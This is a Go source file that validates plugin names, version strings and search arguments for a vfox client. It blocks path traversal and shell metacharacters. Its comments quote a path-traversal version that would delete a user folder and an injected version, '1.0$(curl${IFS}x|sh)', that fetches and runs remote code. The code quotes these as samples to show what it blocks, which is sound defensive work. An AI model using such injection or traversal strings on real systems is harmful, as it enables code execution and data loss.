// Copyright 2026 Han Li and contributors
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//   http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package core

import (
	"strings"
	"unicode"
)

// IsPath reports whether name is more than one name in a folder: it holds a `/`
// or a `\`, or is `.` or `..`. vfox joins versions into the paths of its folders
// as they are and removes the folder of a version before it installs it
// (version-fox/vfox#899), so that a version such as `x/../../../../Documents`
// takes a folder of the user with it. The application hands no such name to vfox.
func IsPath(name string) bool {
	return name == "." || name == ".." || strings.ContainsAny(name, `/\`)
}

// MaxPluginName is the longest name of a plugin, in bytes.
const MaxPluginName = 64

// IsValidPluginName reports whether name may name a plugin, or the alias that a
// plugin is added as: a lower-case letter, then lower-case letters, digits, `_`
// and `-`, MaxPluginName bytes at most. It is the one rule of the application:
// the client of vfox, the profiles and their schema, and the folders of the
// plugins that are read all take it.
//
// vfox looks a plugin up by its name in lower case, so that one with capitals is
// never found again (version-fox/vfox#883). Since 1.1.1 it refuses a name that is
// not a letter followed by letters, digits, `_` and `-`, where an older vfox wrote
// it into `.vfox.toml` as a bare key: a `+` made the file unreadable, and a `.` a
// table of its own.
func IsValidPluginName(name string) bool {
	if name == "" || len(name) > MaxPluginName || name[0] < 'a' || name[0] > 'z' {
		return false
	}
	for i := 1; i < len(name); i++ {
		c := name[i]
		if (c < 'a' || c > 'z') && (c < '0' || c > '9') && c != '_' && c != '-' {
			return false
		}
	}
	return true
}

// IsValidVersion reports whether version can be handed to vfox: it is not empty,
// does not look like a flag, holds no white space, no control character and no
// character that a shell reads as more than a name, and no `@`, and is not a path
// (see IsPath).
//
// It is the one rule of the application for a version, as IsValidPluginName is for a
// plugin: the client of vfox takes it for every command that names a version, and the
// versions that a group remembers are held to it too, whether the person made them,
// an undo put them back or a file brought them in, so that what is stored is what a
// command can be made of. It lives here and not in the client, so that the settings
// can hold a file to it without depending on the client of vfox.
func IsValidVersion(version string) bool {
	return version != "" && !strings.HasPrefix(version, "-") && !strings.ContainsFunc(version, forbiddenInVersion) && !IsPath(version)
}

// shellCharacters are the characters of a command line that the shells give a
// meaning of their own: the substitution of a command or of a variable, the end of
// a command and the pipes and redirections after it, the quotes, the globs, the
// history and brace expansions, a comment and the escape. A version never holds
// one (the versions of the plugins are made of letters, digits and `. - _ + ~ : ,`),
// and the lines that the application writes for a person to paste into a terminal
// or to run in one (`vfox exec …`) carry the version as it is: a plugin chooses
// what it calls a version, and `1.0$(curl${IFS}x|sh)` is no version that may reach
// them. The backslash is here for those who ask about the characters alone: it
// makes a path (see IsPath) before it makes anything else.
const shellCharacters = "$()&|;<>`'\"\\*?![]{}#"

// forbiddenInVersion reports whether a version may not hold r: the `@` that
// separates it from the plugin, a character of shellCharacters, and any white
// space, control or format character (a zero-width space, a mark that turns the
// direction of the text), which a plugin or a person would see as the end of the
// version or not see at all. The `\s` of Go's regular expressions is only
// `[\t\n\f\r ]`, and lets through the no-break space, the vertical tab, the
// separators of lines and NUL.
func forbiddenInVersion(r rune) bool {
	return r == '@' || strings.ContainsRune(shellCharacters, r) || unicode.IsSpace(r) || unicode.IsControl(r) || unicode.Is(unicode.Cf, r)
}

// IsValidSearchArgument reports whether argument can follow the name of a plugin in
// `vfox search`: it is not empty, does not look like a flag that vfox could take, and
// holds no white space and no control character, which a plugin would see as several
// arguments or as none.
//
// It is the rule that the command holds every argument to, and what the settings hold
// the choice of a search that a file brings in to. Which arguments a plugin takes is
// not for it to say: that is the search of the profile of the plugin, whose choices
// the settings do not know.
func IsValidSearchArgument(argument string) bool {
	return argument != "" && !strings.HasPrefix(argument, "-") && !strings.ContainsFunc(argument, func(r rune) bool {
		return unicode.IsSpace(r) || unicode.IsControl(r)
	})
}
